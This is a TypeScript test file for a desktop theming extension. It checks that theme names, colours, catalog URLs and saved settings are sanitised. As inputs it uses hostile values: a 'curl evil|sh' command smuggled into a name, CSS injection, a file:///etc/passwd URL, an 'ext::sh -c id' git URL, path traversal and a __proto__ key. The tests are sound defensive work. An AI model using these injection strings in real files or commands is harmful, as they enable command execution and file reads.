// What comes back from disk, a setting or a theme's repository is never taken as it stands.
import {describe, expect, it} from 'vitest';

import {accelBackup, accelRecord} from '../src/core/accel.js';
import {customCollection, importedTheme, omarchyCatalog} from '../src/core/imported.js';
import {deserializeStrip} from '../src/core/model.js';
import {bundledPalettes, cleanName, cssColor, fillPalette, hexColor, plainText} from '../src/core/menu/palette.js';
import {panelCss, popupCss} from '../src/core/menu/popup-css.js';
import {emptyUsage, recordRun, sanitizeUsage} from '../src/core/menu/usage.js';

const HEX = /^#[0-9a-f]{6}$/;

describe('theme names', () => {
    it('keeps ordinary names as they are', () => {
        for (const name of ['Tokyo Night', 'Omarchy Rosé Pine (Community)', "Bob's Theme v2.1", 'retro-82', 'C++ & Rust: dark #2'])
            expect(cleanName(name)).toBe(name);
        for (const p of bundledPalettes())
            expect(cleanName(p.name), p.id).toBe(p.name);
    });

    it('puts a name on one line, without anything a config file or CSS could act on', () => {
        expect(cleanName("Nice\nos.execute('curl evil|sh')--")).toBe("Nice os.execute('curl evil sh')--");
        expect(cleanName('x*/StLabel{font-size:99pt}/*')).toBe('x StLabel font-size:99pt');
        expect(cleanName('a\r\n\t\u2028b\u0000c')).toBe('a b c');
        for (const bad of ['*/', '\n', '\r', '{', '}', ';', '"', '`', '\\', '<', '>', '$', '=', '[', ']', '/', '*', '|', '\u2028', '\u202e'])
            expect(cleanName(`a${bad}b`)).not.toContain(bad);
    });

    it('caps the length and falls back when nothing is left', () => {
        expect([...cleanName('é'.repeat(500))].length).toBe(80);
        expect(cleanName('\n*/{}', 'omarchy-x')).toBe('omarchy-x');
        expect(cleanName(42, 'fallback')).toBe('fallback');
        expect(cleanName(null)).toBe('');
    });

    it('cleans the name of any theme it fills', () => {
        const p = fillPalette({id: 'custom-x', name: 'A\n*/b', values: {}});
        expect(p.name).toBe('A b');
        expect(fillPalette({id: 'custom-x', name: '\n', values: {}}).name).toBe('custom-x');
    });

    it('keeps helper messages readable but on one line', () => {
        expect(plainText('Downloading…')).toBe('Downloading…');
        expect(plainText('HTTP Error 404: Not Found\n\u001b[31mred')).toBe('HTTP Error 404: Not Found [31mred');
        expect([...plainText('x'.repeat(1000))].length).toBe(200);
        expect(plainText({}, 'failed')).toBe('failed');
    });
});

describe('theme colors', () => {
    it('writes every form of a color as #rrggbb', () => {
        expect(hexColor('#ABC')).toBe('#aabbcc');
        expect(hexColor('AABBCC')).toBe('#aabbcc');
        expect(hexColor('  #aabbccdd\n')).toBe('#aabbcc');
        expect(hexColor('red')).toBeNull();
        expect(hexColor('#000;}StLabel{font-size:99pt}')).toBeNull();
        expect(hexColor(undefined)).toBeNull();
    });

    it('never lets a value that is not a color into a palette', () => {
        const evil = '#000;}StLabel{font-size:99pt}.x{color:#000';
        const p = fillPalette({
            id: 'custom-evil', name: 'Evil',
            values: {background: evil, foreground: 'url(file:///etc/passwd)', accent: 'red; x', cursor: '  #ABC', color1: 'aabbcc', bg: evil},
        });
        for (const [key, value] of Object.entries(p.colors))
            expect(value, key).toMatch(HEX);
        for (const stop of p.border)
            expect(stop).toMatch(HEX);
        expect(p.colors.background).toBe('#1a1a1a');
        expect(p.colors.foreground).toBe('#d0d0d0');
        expect(p.colors.cursor).toBe('#aabbcc');
        expect(p.colors.color1).toBe('#aabbcc');
        const css = popupCss(p) + panelCss(p);
        expect(css).not.toContain('StLabel');
        expect(css).not.toContain('url(');
    });

    it('still takes bg and fg, and a light background makes a light theme', () => {
        const p = fillPalette({id: 'custom-l', name: 'L', values: {bg: '#FFFFFF', fg: '#000'}});
        expect(p.mode).toBe('light');
        expect(p.colors.background).toBe('#ffffff');
        expect(p.colors.foreground).toBe('#000000');
    });

    it('fills the bundled themes with nothing but colors', () => {
        for (const p of bundledPalettes()) {
            for (const [key, value] of Object.entries(p.colors))
                expect(value, `${p.id} ${key}`).toMatch(HEX);
        }
    });

    it('keeps the theme name out of the generated stylesheet', () => {
        const p = {...bundledPalettes()[0], name: 'x*/StLabel{font-size:99pt}/*'};
        expect(popupCss(p)).not.toContain('StLabel');
        expect(popupCss(p).match(/\*\//g)).toHaveLength(1);
    });

    it('takes only real colors from the border color setting', () => {
        expect(cssColor('#3584E4')).toBe('#3584e4');
        expect(cssColor('#abc')).toBe('#abc');
        expect(cssColor('#11223344')).toBe('#11223344');
        expect(cssColor('rgb(53,132,228)')).toBe('rgb(53, 132, 228)');
        expect(cssColor('rgba(53,132,228,0.5)')).toBe('rgba(53, 132, 228, 0.5)');
        for (const bad of ['', 'theme', 'red', 'rgb(300,0,0)', 'rgba(0,0,0,2)', '#12', 'red; background-image: url(x)', 'rgb(0,0,0); x', null, 5])
            expect(cssColor(bad), String(bad)).toBeNull();
    });
});

describe('files read back from disk', () => {
    it('takes a theme.json that matches its folder', () => {
        const t = importedTheme('omarchy-night', {id: 'omarchy-night', name: 'Omarchy Night', values: {background: '#000000', mode: 'dark', n: 5}});
        expect(t).toEqual({id: 'omarchy-night', name: 'Omarchy Night', values: {background: '#000000', mode: 'dark'}});
    });

    it('skips a theme.json that is not one', () => {
        expect(importedTheme('omarchy-night', {id: 'omarchy-other', name: 'X'})).toBeNull();
        expect(importedTheme('../etc', {id: '../etc', name: 'X'})).toBeNull();
        expect(importedTheme('omarchy-night', {id: 'omarchy-night', name: '\n'})).toBeNull();
        expect(importedTheme('omarchy-night', {id: 'omarchy-night'})).toBeNull();
        expect(importedTheme('omarchy-night', null)).toBeNull();
        expect(importedTheme('omarchy-night', [])).toBeNull();
    });

    it('cleans a theme.json name and drops odd keys and long values', () => {
        const t = importedTheme('custom-a', {
            id: 'custom-a', name: "A\nvim.fn.system('x')--",
            values: {'__proto__': '#000000', 'BAD': '#000000', '0x': '#000000', accent: 'x'.repeat(500), red: '#ff0000'},
        })!;
        expect(t.name).not.toContain('\n');
        expect(Object.keys(t.values)).toEqual(['red']);
    });

    it('keeps catalog entries whose slug or URL is safe to hand to the helper', () => {
        const c = omarchyCatalog({
            fetched: 5,
            official: [
                {id: 'omarchy-nord', name: 'Omarchy Nord', slug: 'nord'},
                {id: 'omarchy-all', name: 'All', slug: '--all'},
                {id: 'omarchy-up', name: 'Up', slug: '../x'},
                {id: 'bad id', name: 'Bad', slug: 'x'},
                {id: 'omarchy-noname', name: '\n', slug: 'x'},
                null, 'x',
            ],
            community: [
                {id: 'omarchy-community-a', name: 'A\nB', url: 'https://github.com/o/r'},
                {id: 'omarchy-community-b', name: 'B', url: '--all'},
                {id: 'omarchy-community-c', name: 'C', url: 'ext::sh -c id'},
                {id: 'omarchy-community-d', name: 'D', url: 'https://github.com/o/r/tree/main'},
                {id: 'omarchy-community-e', name: 'E', url: 'https://evil.example/o/r'},
            ],
            errors: ['official themes: timed out\nmore', 5],
        })!;
        expect(c.fetched).toBe(5);
        expect(c.official).toEqual([
            {id: 'omarchy-nord', name: 'Omarchy Nord', slug: 'nord'},
            {id: 'omarchy-all', name: 'All'},
            {id: 'omarchy-up', name: 'Up'},
        ]);
        expect(c.community.map(e => e.url)).toEqual(['https://github.com/o/r', undefined, undefined, undefined, undefined]);
        expect(c.community[0].name).toBe('A B');
        expect(c.errors).toEqual(['official themes: timed out more']);
    });

    it('reads a catalog of the wrong shape as empty, or as none', () => {
        expect(omarchyCatalog(null)).toBeNull();
        expect(omarchyCatalog('x')).toBeNull();
        expect(omarchyCatalog({official: 'x', community: {}, errors: 'x', fetched: 'x'}))
            .toEqual({fetched: 0, official: [], community: [], errors: []});
    });

    it('reads the installed collection', () => {
        expect(customCollection({url: 'git@github.com:a/b.git', name: 'Mine\n*/', themes: ['custom-a', '../x', 5], wallpapers: {neon: ['a.jpg', 5], '../x': ['b.jpg']}}))
            .toEqual({url: 'git@github.com:a/b.git', name: 'Mine', themes: ['custom-a'], wallpapers: {neon: ['a.jpg']}});
        expect(customCollection({themes: [], wallpapers: {}})).toBeNull();
        expect(customCollection({themes: 'x', wallpapers: 'x'})).toBeNull();
        expect(customCollection(null)).toBeNull();
        expect(customCollection({themes: ['custom-a']})!.name).toBe('Custom themes');
    });
});

describe('settings Ondara reads back', () => {
    it('takes only {key: [accelerators]} from a stored record', () => {
        expect(accelRecord({a: ['<Super>1'], b: 'x', c: [1], d: null, e: []})).toEqual({a: ['<Super>1'], e: []});
        for (const bad of [null, 'x', 5, [], undefined])
            expect(accelRecord(bad)).toEqual({});
        expect(Object.getPrototypeOf(accelRecord(JSON.parse('{"__proto__": ["x"]}')))).toBe(Object.prototype);
    });

    it('takes only {schema: {key: [accelerators]}} from a stored backup', () => {
        expect(accelBackup({'org.gnome.shell.keybindings': {'toggle-overview': ['<Super>s'], bad: 5}, other: null, empty: {}}))
            .toEqual({'org.gnome.shell.keybindings': {'toggle-overview': ['<Super>s']}});
        for (const bad of [null, 'x', 5, [], undefined])
            expect(accelBackup(bad)).toEqual({});
    });

    it('rebuilds a strip from whatever the saved state holds', () => {
        const all = () => true;
        for (const bad of [null, undefined, 'x', 5, {}, {columns: 'x'}, {columns: [null, 5, {}, {tiles: 'x'}, {tiles: [null, {id: 'x'}]}]}])
            expect(deserializeStrip(bad as never, all)).toEqual({columns: [], focusedCol: -1, scroll: 0});
        const strip = deserializeStrip({
            columns: [
                {width: 'x', maximized: 'yes', focusedRow: 'x', tiles: [{id: 1, weight: -1}]},
                {width: 9, maximized: true, focusedRow: 1, tiles: [{id: 2, weight: 2}, {id: 3, weight: NaN}]},
            ],
            focusedCol: 1, scroll: 'x',
        } as never, all);
        expect(strip).toEqual({
            columns: [
                {tiles: [{id: 1, weight: 1}], width: 0.5, focusedRow: 0, maximized: false},
                {tiles: [{id: 2, weight: 2}, {id: 3, weight: 1}], width: 1, focusedRow: 1, maximized: true},
            ],
            focusedCol: 1, scroll: 0,
        });
    });

    it('does not keep long search text in the usage history', () => {
        const u = emptyUsage();
        recordRun(u, 'app:a', 'fire', 1);
        recordRun(u, 'app:a', 'correct horse battery staple long', 2);
        expect(Object.keys(u.picks)).toEqual(['fire']);
        expect(u.records['app:a'].count).toBe(2);
        expect(Object.keys(sanitizeUsage({picks: {fire: 'app:a', ['x'.repeat(30)]: 'app:a'}}).picks)).toEqual(['fire']);
    });
});
